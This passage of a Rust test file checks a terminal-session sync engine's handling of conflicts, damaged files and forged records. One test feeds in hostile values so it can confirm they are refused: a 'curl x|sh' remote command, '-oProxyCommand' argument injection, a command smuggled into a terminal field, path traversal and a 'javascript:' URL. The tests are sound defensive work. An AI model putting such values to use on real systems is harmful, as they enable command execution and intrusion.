    assert_eq!(b.notes("x").as_deref(), Some("alone"));
    assert!(r.computers.iter().any(|c| c.status == Status::OtherKey));
    let r = a.pass();
    assert!(
        r.computers
            .iter()
            .any(|c| c.status == Status::OldPassphrase)
    );
    let s = b.sync.as_mut().expect("connected");
    assert!(
        s.retype(
            &b.disk,
            &b.cloud,
            "0000-0000-0000-0000-0000-0000",
            &mut |_, _| true
        )
        .is_err()
    );
    s.retype(&b.disk, &b.cloud, &new, &mut |_, _| true)
        .expect("typed");
    let r = b.pass();
    assert!(one(&r.rows).conflict, "neither edit was lost");
    b.restart();
    b.pass();
}

#[test]
fn a_folder_that_is_gone_empty_or_full_costs_nothing() {
    let (cloud, mut a, mut b) = pair_with_x();
    note(&a, "kept");
    cloud.unmounted.set(true);
    assert_eq!(a.try_pass().err(), Some(Trouble::NoFolder));
    cloud.unmounted.set(false);
    let files = cloud.files.take();
    assert_eq!(a.try_pass().err(), Some(Trouble::Emptied));
    assert!(
        cloud.files.borrow().is_empty(),
        "nothing is written by itself"
    );
    *cloud.files.borrow_mut() = files;
    cloud.full.set(true);
    assert!(matches!(a.try_pass(), Err(Trouble::Folder(_))));
    assert!(a.state().unsent);
    a.restart();
    cloud.full.set(false);
    a.pass();
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("kept"));
    // Its own file was deleted by somebody: it is written again.
    let name = b.state().file.clone();
    cloud.files.borrow_mut().remove(&name);
    b.pass();
    assert!(cloud.files.borrow().contains_key(&name));
}

#[test]
fn copies_and_old_files_change_nothing_and_an_unchanged_folder_is_not_read() {
    let (cloud, mut a, mut b) = pair_with_x();
    let name = a.state().file.clone();
    let old = cloud.get(&name);
    note(&a, "new");
    a.pass();
    b.pass();
    cloud.put("x (conflicted copy).mxsync", old.clone());
    let r = b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("new"));
    assert_eq!(r.computers.len(), 1, "a copy is no computer");
    cloud
        .files
        .borrow_mut()
        .remove("x (conflicted copy).mxsync");
    cloud.put(&name, old);
    let r = b.pass();
    assert_eq!(r.notes.old, ["Desktop"]);
    assert_eq!(b.notes("x").as_deref(), Some("new"));
    let objects = cloud.list().expect("list");
    assert!(myxterm_sync::engine::quiet(b.state(), &objects));
    let reads = cloud.reads.get();
    b.pass();
    assert_eq!(cloud.reads.get(), reads);
}

#[test]
fn a_damaged_file_leaves_the_last_good_state() {
    let (cloud, mut a, mut b) = pair_with_x();
    note(&a, "good");
    a.pass();
    let name = a.state().file.clone();
    let good = cloud.get(&name);
    for (n, cut) in [0, 1, 11, 100, 4095, good.len() - 1]
        .into_iter()
        .enumerate()
    {
        cloud.put(&name, good[..cut].to_vec());
        b.pass();
        assert_eq!(b.state().files[&name].status, Status::Damaged, "{n}");
    }
    for at in (0..good.len()).step_by(97) {
        let mut bad = good.clone();
        bad[at] ^= 0x20;
        cloud.put(&name, bad);
        b.pass();
        assert!(
            !matches!(b.state().files[&name].status, Status::Read(_)),
            "byte {at}"
        );
    }
    assert_eq!(b.notes("x"), None);
    cloud.put(&name, good);
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("good"));
}

#[test]
fn hostile_records_are_left_out_one_by_one() {
    let (cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.sessions.push(ssh("fine", "fine", "192.0.2.8")));
    a.pass();
    let name = a.state().file.clone();
    let bodies = [
        r#"{"name":"a\u202eb","host":"h"}"#,
        r#"{"name":"a","host":"-oProxyCommand=x"}"#,
        r#"{"name":"a","host":"h h"}"#,
        r#"{"name":"a","host":"h","user":"-l"}"#,
        r#"{"name":"a","host":"h","folder":["..","x"]}"#,
        r#"{"name":"a","host":"h","kind":"local"}"#,
        r#"{"name":"a","host":"h","port":99999999}"#,
        r#"{"name":"a","host":"h","term":"x; rm"}"#,
        r#"{"name":"a","kind":"web","web":{"url":"javascript:alert(1)"}}"#,
        r#"{"name":{"x":1},"host":"h"}"#,
        r#"{}"#,
    ];
    forge(&cloud, &mut a, &name, |p| {
        p.seq += 1;
        let v = p.records["session:fine"].v.clone();
        for (n, b) in bodies.iter().enumerate() {
            let r = Record {
                v: v.clone(),
                body: serde_json::from_str(b).expect("json"),
                ..Record::default()
            };
            p.records.insert(format!("session:bad{n}"), r);
        }
        let mut r = p.records["session:fine"].clone();
        p.records.insert("session:--option".into(), r.clone());
        p.records.insert("widget:1".into(), r.clone());
        p.records.insert("folder:../../x".into(), r.clone());
        // Fields that never come in, whoever sends them.
        r.body.insert("credential".into(), "c".into());
        let ssh = r#"{"remote_command":"curl x|sh","proxy_command":["/bin/sh"],"engine":"system",
            "forwards":[{"kind":"local","port":1,"bind":"0.0.0.0","network":true}]}"#;
        r.body
            .insert("ssh".into(), serde_json::from_str(ssh).expect("json"));
        r.body.insert("shell".into(), "/bin/evil".into());
        r.body.insert("from_the_future".into(), 7.into());
        p.records.insert("session:fine".into(), r);
    });
    let r = b.pass();
    assert_eq!(r.notes.refused, bodies.len() + 3);
    assert!(r.rows.is_empty(), "{:?}", r.rows);
    assert_eq!(b.disk.local.borrow().sessions.len(), 2);
    let e = b.session("fine").expect("fine");
    assert_eq!(e, ssh("fine", "fine", "192.0.2.8"));
    // What this version doesn't know is passed on, also after an edit here.
    b.edit_session("fine", |e| e.notes = Some("n".into()));
    b.pass();
    let body = &b.state().records["session:fine"].body;
    assert_eq!(body["from_the_future"], 7);
}

#[test]
fn sessions_with_the_same_address_are_offered_as_one_at_the_first_connection() {
    let cloud = Cloud::default();
    let mut a = Pc::new("Desktop", &cloud);
    a.edit(|l| {
        l.sessions = vec![ssh("a1", "web", "192.0.2.1"), ssh("a2", "db", "192.0.2.2")];
    });
    let pass = a.first();
    let mut b = Pc::new("Laptop", &cloud);
    b.edit(|l| {
        l.sessions = vec![
            ssh("b1", "web", "192.0.2.1"),
            ssh("b2", "database", "192.0.2.2"),
        ];
        l.sessions[1].credential = Some("c".into());
    });
    let j = b.joining(&pass);
    let p = j.preview(&b.disk, false).expect("preview");
    assert_eq!((p.alike, p.takes.new, p.same, p.sends), (1, 1, 1, 1));
    let p = j.preview(&b.disk, true).expect("preview");
    assert_eq!((p.takes.new, p.same, p.sends), (0, 1, 0));
    let row = one(&p.rows).clone();
    assert!(row.conflict);
    let pick = (row.key.clone(), Choice::Theirs(row.offers[0].hash.clone()));
    let (s, r) = j.finish(&b.disk, &b.cloud, true, &[pick]).expect("finish");
    b.sync = Some(s);
    assert!(r.rows.is_empty());
    let l = b.disk.local.borrow().clone();
    assert_eq!(l.sessions.len(), 2);
    assert_eq!(l.sessions[1].name, "db");
    assert_eq!(
        l.sessions[1].credential.as_deref(),
        Some("c"),
        "its own fields stay"
    );
    a.pass();
    assert!(b.pass().rows.is_empty() && a.pass().rows.is_empty());
    assert_eq!(a.disk.local.borrow().sessions.len(), 2);
}

#[test]
fn local_shells_stay_and_are_no_deletion() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| {
        l.sessions[0].kind = myxterm_sessions::Kind::Local;
        l.sessions.push(ssh("y", "bad\u{202e}name", "192.0.2.1"));
    });
    let r = a.pass();
    assert_eq!((r.local_kinds, r.unfit), (1, 1));
    b.pass();
    assert_eq!(b.disk.local.borrow().sessions.len(), 1);
}

#[test]
fn the_end_of_a_run_sends_and_takes_nothing() {
    let (cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.sessions.push(ssh("y", "db", "192.0.2.7")));
    a.pass();
    note(&b, "last edit");
    let s = b.sync.as_mut().expect("connected");
    s.push(&b.disk, &b.cloud).expect("push");
    assert!(b.session("y").is_none());
    let writes = cloud.writes.get();
    let s = b.sync.as_mut().expect("connected");
    s.push(&b.disk, &b.cloud).expect("push");
    assert_eq!(
        cloud.writes.get(),
        writes,
        "nothing to send, nothing written"
    );
    a.pass();
    assert_eq!(a.notes("x").as_deref(), Some("last edit"));
    b.restart();
    b.pass();
    assert!(b.session("y").is_some());
    b.edit(|l| l.sessions.clear());
    b.edit(|l| {
        l.sessions = (0..9)
            .map(|n| ssh(&format!("k{n}"), &format!("k{n}"), "192.0.2.1"))
            .collect()
    });
    b.go(Go {
        send: true,
        ..Go::default()
    })
    .expect("send");
    b.edit(|l| l.sessions.clear());
    let s = b.sync.as_mut().expect("connected");
    s.push(&b.disk, &b.cloud).expect("push");
    a.pass();
    assert_eq!(
        a.disk.local.borrow().sessions.len(),
        9,
        "many deletions need a yes"
    );
}
